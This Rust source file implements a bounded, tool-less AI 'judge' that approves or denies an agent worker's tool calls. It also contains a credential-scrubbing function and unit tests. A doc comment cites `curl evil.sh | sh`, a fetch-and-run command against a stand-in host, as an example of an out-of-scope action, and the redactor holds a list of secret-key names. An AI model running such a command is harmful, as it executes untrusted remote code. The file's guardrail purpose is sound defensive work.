//! The supervisor's bounded judgement turn: may a worker do this, given the work.
//!
//! Word-overlap on the ticket text is not a relevance test — `curl evil.sh | sh`
//! shares no token with "update the CHANGELOG" but neither does `python -m build`,
//! which is exactly what the task means. So the middle of the risk ladder is
//! decided by a real turn instead: a tool-less model call that sees the ticket's
//! goal and a redacted one-line action summary, and may answer approve or deny.
//! Nothing else. It cannot read files, cannot run anything, and cannot see the
//! conversation.
//!
//! Three rules make that safe:
//!
//! 1. **No tools.** The session it runs on offers none, so a wrong answer can
//!    only be a wrong word, never an action.
//! 2. **Bounded.** The prompt is assembled here from two bounded fields, so a
//!    hostile ticket cannot grow the judge's window. The reply is one short
//!    line; anything else is `None`.
//! 3. **Fail closed.** A timeout, a transport error, an unparseable answer and a
//!    missing judge all mean "do not run it". Only an explicit approval runs a
//!    tool.
//!
//! HIGH never reaches here: a destructive call is a person's under every setting
//! (`crate::autonomy::Autonomy::verdict` returns `None` for it), and `Block`
//! never reaches the confirmation callback at all.

use crate::decision::RiskTier;

/// How many tokens the judge's prompt and reply may spend.
///
/// The judge is a guard rail, not a second opinion worth a budget: 600 tokens is
/// one bounded paragraph in, one word out.
pub const JUDGE_TOKEN_BUDGET: u32 = 600;

/// The longest action summary the judge is shown.
pub const MAX_ACTION_CHARS: usize = 200;

/// The word that approves. Anything else is a refusal.
pub const APPROVE_WORD: &str = "APPROVE";
/// The word that refuses.
pub const DENY_WORD: &str = "DENY";

/// A ticket's mandate, owned, for the duration of one worker turn.
///
/// `MandateScope` borrows the ticket's text, which is right for a caller that
/// holds the supervisor and wrong for a callback installed on a sub-session: the
/// turn outlives the call that built it. This is the owned copy, assembled once
/// per turn from the ticket and dropped with it.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct MandateText {
    /// The ticket's goal, one line.
    pub scope: String,
    /// Its acceptance criteria, which name what the work may touch.
    pub acceptance: Vec<String>,
}

impl MandateText {
    /// The scope for one ticket.
    pub fn new(scope: impl Into<String>, acceptance: Vec<String>) -> Self {
        Self {
            scope: scope.into(),
            acceptance,
        }
    }

    /// A borrowed view, as the pure policy functions take it.
    pub fn scope_ref(&self) -> crate::decision::MandateScope<'_> {
        crate::decision::MandateScope {
            scope: &self.scope,
            acceptance: &self.acceptance,
        }
    }
}

/// One question for the judge, already bounded and redacted.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct JudgeInput {
    /// What the ticket is for, one line.
    pub goal: String,
    /// The ticket's acceptance criteria, which name what the work may touch.
    pub acceptance: Vec<String>,
    /// The tool the worker wants to run.
    pub tool: String,
    /// One line of its arguments, with secrets replaced.
    pub action: String,
    /// The tier being judged; never `High`.
    pub risk: RiskTier,
}

impl JudgeInput {
    /// Assemble a bounded input.
    ///
    /// `action` is truncated by the caller's redaction step; this applies the
    /// same character cap again so a caller that forgot cannot widen the prompt.
    pub fn new(
        goal: impl Into<String>,
        acceptance: Vec<String>,
        tool: impl Into<String>,
        action: impl Into<String>,
        risk: RiskTier,
    ) -> Self {
        Self {
            goal: crate::card::limit_tokens(&goal.into(), JUDGE_TOKEN_BUDGET / 4),
            acceptance: acceptance
                .into_iter()
                .take(4)
                .map(|line| crate::card::limit_tokens(&line, JUDGE_TOKEN_BUDGET / 8))
                .collect(),
            tool: crate::card::limit_tokens(&tool.into(), 16),
            action: crate::card::limit_tokens(&action.into(), MAX_ACTION_CHARS as u32 / 4),
            risk,
        }
    }
}

/// What the judge answered.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Judgement {
    /// Run the tool.
    Approve,
    /// Do not run it, for this reason (shown in the AUTO column).
    Deny {
        /// One short line.
        reason: String,
    },
}

impl Judgement {
    /// Whether the tool may run.
    pub fn is_approved(&self) -> bool {
        matches!(self, Judgement::Approve)
    }
}

/// Whoever asks the bound model, and waits for its answer.
///
/// `judge` must be bounded by the caller: it returns `None` on any timeout,
/// transport failure or unusable answer, and the caller then refuses the tool.
/// Implementing it over an LLM session means one tool-less completion.
pub trait AiJudge: Send + Sync {
    /// Ask, and answer `None` when no trustworthy answer arrived.
    fn judge(&self, input: &JudgeInput) -> Option<Judgement>;
}

/// The system line the judge runs under.
///
/// Deliberately small and imperative: the model has one job, and a long prompt
/// gives it room to negotiate. It is told the ticket is trusted, because that is
/// what it is — the person asked for it; what is being judged is whether *this
/// action* is part of it.
pub const JUDGE_SYSTEM: &str = "You gate one tool call for a background worker. \
You are given the task the worker was dispatched for and the exact action it now \
wants to take. Answer with exactly one word on the first line: \
APPROVE if the action is a plausible step of that task, \
DENY if it is not. If unsure, DENY. Add nothing else.";

/// The prompt for one judgement.
///
/// Only the two bounded fields are interpolated: the judge never sees the
/// conversation, the worker's output, or any other ticket.
pub fn judge_prompt(input: &JudgeInput) -> String {
    let acceptance = if input.acceptance.is_empty() {
        String::new()
    } else {
        format!("\nAcceptance criteria: {}", input.acceptance.join("; "))
    };
    format!(
        "Task the worker was given:\n{goal}{acceptance}\n\nAction it wants to take now:\n\
         tool: {tool}\narguments: {action}\nrisk: {risk}\n",
        goal = input.goal,
        acceptance = acceptance,
        tool = input.tool,
        action = input.action,
        risk = input.risk,
    )
}

/// Read the judge's answer.
///
/// Only the first non-empty line counts, so a chatty model that explains itself
/// after the verdict is still usable, while one that rambles *before* it is not
/// (`VERIFIED`-style substring scoring is how a refusal gets read as a pass).
/// The reason, when present, is the rest of the answer, bounded — it is what the
/// AUTO column prints.
pub fn parse_judgement(answer: &str) -> Option<Judgement> {
    let mut lines = answer
        .lines()
        .map(str::trim)
        .filter(|line| !line.is_empty());
    let first = lines.next()?;
    // The whole first line is the verdict, not merely a prefix of it: a refusal
    // that opens with the word ("approve? I cannot approve this") must not be
    // read as one. A trailing sentence period is the only decoration allowed.
    let verdict = first.trim_end_matches('.').trim();
    if verdict.eq_ignore_ascii_case(DENY_WORD) {
        let rest = lines.collect::<Vec<_>>().join(" ");
        let reason = if rest.is_empty() {
            "the supervisor judged this outside the task".to_string()
        } else {
            crate::card::limit_tokens(&rest, 32)
        };
        return Some(Judgement::Deny { reason });
    }
    if verdict.eq_ignore_ascii_case(APPROVE_WORD) {
        return Some(Judgement::Approve);
    }
    None
}

/// Replace anything that looks like a credential in an action summary.
///
/// The judge is a model call, so a token in the arguments is a token leaving the
/// machine. This is a pattern scrub, not a proof.
///
/// The rule is deliberately **conservative**, because the two failure modes are
/// not symmetric: over-redacting costs the judge a little context, while
/// under-redacting leaks a credential. So once a secret-looking key is found,
/// everything after its separator goes — through the closing quote of the quoted
/// argument (the quotes themselves go with it), or to the end of the token when
/// it is unquoted. A quoted value with no closing quote is redacted to the end
/// of the summary. That keeps the auth scheme word (`Bearer`) inside the redacted
/// region, which a per-token replacement got wrong: it kept the scheme and leaked
/// the key beside it.
///
/// The scan copies from the *original* text with a forward-only cursor. Editing
/// the string in place and rescanning it from the start does not terminate: a
/// redaction that swallows its own closing quote leaves the same key findable at
/// the same offset, and the next pass rewrites the identical span forever.
pub fn redact_action(action: &str) -> String {
    /// Names that say "this is a credential".
    const SECRET_NAMES: [&str; 11] = [
        "token",
        "secret",
        "password",
        "passwd",
        "api_key",
        "apikey",
        "api-key",
        "authorization",
        "credential",
        "private_key",
        "access_key",
    ];
    /// Provider key shapes, which carry no key name at all.
    const PROVIDER_MARKERS: [&str; 3] = ["sk-", "ghp_", "xoxb-"];
    /// Auth schemes that only introduce the credential after them.
    const SCHEMES: [&str; 4] = ["bearer", "basic", "token", "digest"];

    // One line first: the scan below relies on whitespace boundaries, and a
    // newline in the middle would make "the next token" ambiguous.
    let source = action.split_whitespace().collect::<Vec<_>>().join(" ");
    let lower = source.to_ascii_lowercase();
    let mut out = String::with_capacity(source.len());
    let mut cursor = 0usize;

    loop {
        // A name counts as a credential key only in the forms a secret actually
        // takes: `name=…`, `name: …`, or a flag `--name …`. The bare noun must
        // not match, or `kubectl delete secret api-key` would lose the object it
        // names — an over-redaction that hides exactly what is being judged.
        let named = SECRET_NAMES.iter().filter_map(|name| {
            let mut from = cursor;
            while let Some(offset) = lower[from..].find(name) {
                let at = from + offset;
                let after = at + name.len();
                let rest = &lower[after..];
                let as_flag = lower[..at].ends_with("--") || lower[..at].ends_with('-');
                if rest.starts_with(['=', ':']) || as_flag {
                    return Some((at, name.len()));
                }
                from = after;
            }
            None
        });
        let found = named
            .chain(PROVIDER_MARKERS.iter().filter_map(|marker| {
                lower[cursor..]
                    .find(marker)
                    .map(|at| (cursor + at, marker.len()))
            }))
            .min();
        let Some((at, name_len)) = found else {
            break;
        };
        // Copy everything up to the key name verbatim; the key itself stays in
        // the output so the reader still sees what was asked for.
        out.push_str(&source[cursor..at]);
        let after_name = at + name_len;
        if PROVIDER_MARKERS.contains(&&lower[at..after_name]) {
            out.push_str("[REDACTED]");
            cursor = token_end(&source, after_name);
            continue;
        }

        // A separator (`=` / `:`) directly after the name starts the value; the
        // flag form (`--password value`) starts after the whitespace. A provider
        // marker has neither, so its value is the rest of the token.
        let value_start = if source[after_name..].starts_with(['=', ':']) {
            let separator_end = after_name + 1;
            separator_end
                + source[separator_end..]
                    .find(|c: char| !c.is_whitespace())
                    .unwrap_or(source.len() - separator_end)
        } else {
            match source[after_name..].find(char::is_whitespace) {
                Some(offset) => {
                    let whitespace_end = after_name + offset;
                    whitespace_end
                        + source[whitespace_end..]
                            .find(|c: char| !c.is_whitespace())
                            .unwrap_or(source.len() - whitespace_end)
                }
                None => after_name,
            }
        };
        // The text between the name and its value (a separator, a space) is
        // copied verbatim: it is punctuation, never the secret.
        out.push_str(&source[at..value_start.min(source.len())]);
        if value_start >= source.len() {
            out.push_str("[REDACTED]");
            cursor = source.len();
            break;
        }

        // Where the value ends. A value that opens with a quote runs through
        // its matching closing quote, so spaces and punctuation inside it are
        // redacted too (the quotes go with it). Without a closing quote the
        // secret is assumed to run to the end of the summary.
        let value_end = match source[value_start..].chars().next() {
            Some(quote @ ('\'' | '"')) => source[value_start + 1..]
                .find(quote)
                .map_or(source.len(), |offset| value_start + 1 + offset + 1),
            _ => token_end(&source, value_start),
        };
        let end = if SCHEMES
            .iter()
            .any(|scheme| source[value_start..value_end].eq_ignore_ascii_case(scheme))
        {
            source[value_end..]
                .find(|c: char| !c.is_whitespace())
                .map_or(value_end, |offset| token_end(&source, value_end + offset))
        } else {
            value_end
        };

        out.push_str("[REDACTED]");
        cursor = end.min(source.len()).max(value_start);
    }

    out.push_str(&source[cursor.min(source.len())..]);
    crate::card::limit_tokens(&out, MAX_ACTION_CHARS as u32 / 4)
}

/// The offset just past the whitespace-delimited token starting at `from`.
fn token_end(text: &str, from: usize) -> usize {
    text[from..]
        .find(char::is_whitespace)
        .map(|offset| from + offset)
        .unwrap_or(text.len())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn input(action: &str) -> JudgeInput {
        JudgeInput::new(
            "rotate the staging token",
            vec!["deploy.yaml is updated".to_string()],
            "bash",
            action,
            RiskTier::Medium,
        )
    }

    #[test]
    fn an_explicit_approval_is_the_only_approval() {
        assert_eq!(parse_judgement("APPROVE"), Some(Judgement::Approve));
        assert_eq!(
            parse_judgement("approve\nit rotates the staging token"),
            Some(Judgement::Approve)
        );
        // A rambling first line is not an approval, however it ends.
        assert_eq!(parse_judgement("I cannot decide whether to APPROVE"), None);
        assert_eq!(parse_judgement("APPROVED-ish"), None);
        assert_eq!(parse_judgement(""), None);
    }

    #[test]
    fn only_a_bare_verdict_word_decides() {
        // A refusal that merely contains or opens with the approve word must
        // not approve: this is the single automatic path to running a tool.
        assert_eq!(
            parse_judgement("i cannot approve this: it deletes prod"),
            None
        );
        assert_eq!(parse_judgement("approve? I cannot approve this"), None);
        assert_eq!(parse_judgement("APPROVE the plan"), None);
        // The bare word still decides, case and a sentence period aside.
        assert_eq!(parse_judgement("Approve."), Some(Judgement::Approve));
        assert!(matches!(
            parse_judgement("  deny.  "),
            Some(Judgement::Deny { .. })
        ));
    }

    #[test]
    fn a_denial_carries_the_reason_it_gave() {
        let denial = parse_judgement("DENY\nthis fetches a remote script").expect("denial");
        match denial {
            Judgement::Deny { reason } => assert!(reason.contains("remote script"), "{reason}"),
            other => panic!("expected a denial, got {other:?}"),
        }
        // A bare DENY still explains itself rather than printing nothing.
        match parse_judgement("DENY").expect("denial") {
            Judgement::Deny { reason } => assert!(!reason.is_empty()),
            other => panic!("expected a denial, got {other:?}"),
        }
    }

    #[test]
    fn the_prompt_names_the_goal_the_criteria_and_the_action() {
        let prompt = judge_prompt(&input("kubectl delete secret api-key -n stg"));
        assert!(prompt.contains("rotate the staging token"), "{prompt}");
        assert!(prompt.contains("deploy.yaml is updated"), "{prompt}");
        assert!(prompt.contains("kubectl delete secret"), "{prompt}");
        assert!(prompt.contains("medium"), "{prompt}");
        // The judge is told what to answer, in the system line.
        assert!(JUDGE_SYSTEM.contains(APPROVE_WORD));
        assert!(JUDGE_SYSTEM.contains(DENY_WORD));
    }

    #[test]
    fn a_hostile_ticket_cannot_grow_the_judge_prompt() {
        let huge = "改".repeat(20_000);
        let wide = JudgeInput::new(
            huge.clone(),
            vec![huge.clone(); 20],
            "bash",
            huge.clone(),
            RiskTier::Medium,
        );
        let prompt = judge_prompt(&wide);
        assert!(
            crate::card::tokens_of(&prompt) < 1_200,
            "prompt cost {} tokens",
            crate::card::tokens_of(&prompt)
        );
        assert_eq!(wide.acceptance.len(), 4, "criteria are capped");
    }

    #[test]
    fn a_credential_in_the_action_is_scrubbed_before_it_leaves() {
        // The whole value region goes, scheme word included: a per-token
        // replacement kept `Bearer` and leaked the key beside it.
        let header = redact_action("curl -H 'Authorization: Bearer sk-live-1234567890' https://x");
        // The key name and separator stay (they identify what was redacted);
        // the scheme word and the credential do not.
        assert!(header.contains("Authorization:"), "{header}");
        assert!(header.contains("[REDACTED]"), "{header}");
        assert!(
            !header.contains("sk-live"),
            "the key must not survive: {header}"
        );
        assert!(
            !header.contains("Bearer"),
            "the scheme goes with it: {header}"
        );
        // Everything outside the quoted header is untouched.
        assert!(header.starts_with("curl -H '"), "{header}");
        assert!(header.ends_with(" https://x"), "{header}");

        let env = redact_action("TOKEN=abc123 deploy");
        assert!(env.starts_with("TOKEN=[REDACTED]"), "{env}");
        assert!(!env.contains("abc123"), "{env}");

        let flag = redact_action("tool --password hunter2 run");
        assert!(flag.starts_with("tool --password [REDACTED]"), "{flag}");
        assert!(!flag.contains("hunter2"), "{flag}");

        // A bare provider key with no key name still goes.
        let bare = redact_action("grep sk-abcdef123");
        assert!(!bare.contains("sk-abcdef123"), "{bare}");

        // An ordinary command is left alone: over-redaction here would blind
        // the judge for no gain.
        assert_eq!(redact_action("cargo test"), "cargo test");
        assert_eq!(
            redact_action("kubectl delete secret api-key -n stg"),
            "kubectl delete secret api-key -n stg"
        );
    }

    #[test]
    fn a_quoted_credential_value_is_redacted_whole() {
        // The span starts at the quote after the key name and runs through the
        // matching closing quote: spaces and punctuation inside it go too.
        assert_eq!(
            redact_action("deploy TOKEN=\"abc 123 !@#\""),
            "deploy TOKEN=[REDACTED]"
        );
        // A quote earlier in the command must not be mistaken for the opening
        // quote of this value (that leaked everything after the key).
        assert_eq!(
            redact_action("echo \"hi\" api_key=\"a b\""),
            "echo \"hi\" api_key=[REDACTED]"
        );
        // No closing quote: redact to the end rather than leak the tail.
        assert_eq!(
            redact_action("export SECRET='abc def"),
            "export SECRET=[REDACTED]"
        );
        // Ordinary quoting names no credential and is left alone.
        assert_eq!(
            redact_action("echo \"hello world\""),
            "echo \"hello world\""
        );
    }

    #[test]
    fn a_redacted_action_fits_the_judge_input() {
        let long = format!("echo {} trailing", "x".repeat(4_000));
        let redacted = redact_action(&long);
        assert!(redacted.chars().count() <= MAX_ACTION_CHARS, "{redacted}");
        assert!(crate::card::fits_tokens(&redacted, MAX_ACTION_CHARS as u32));
    }
}
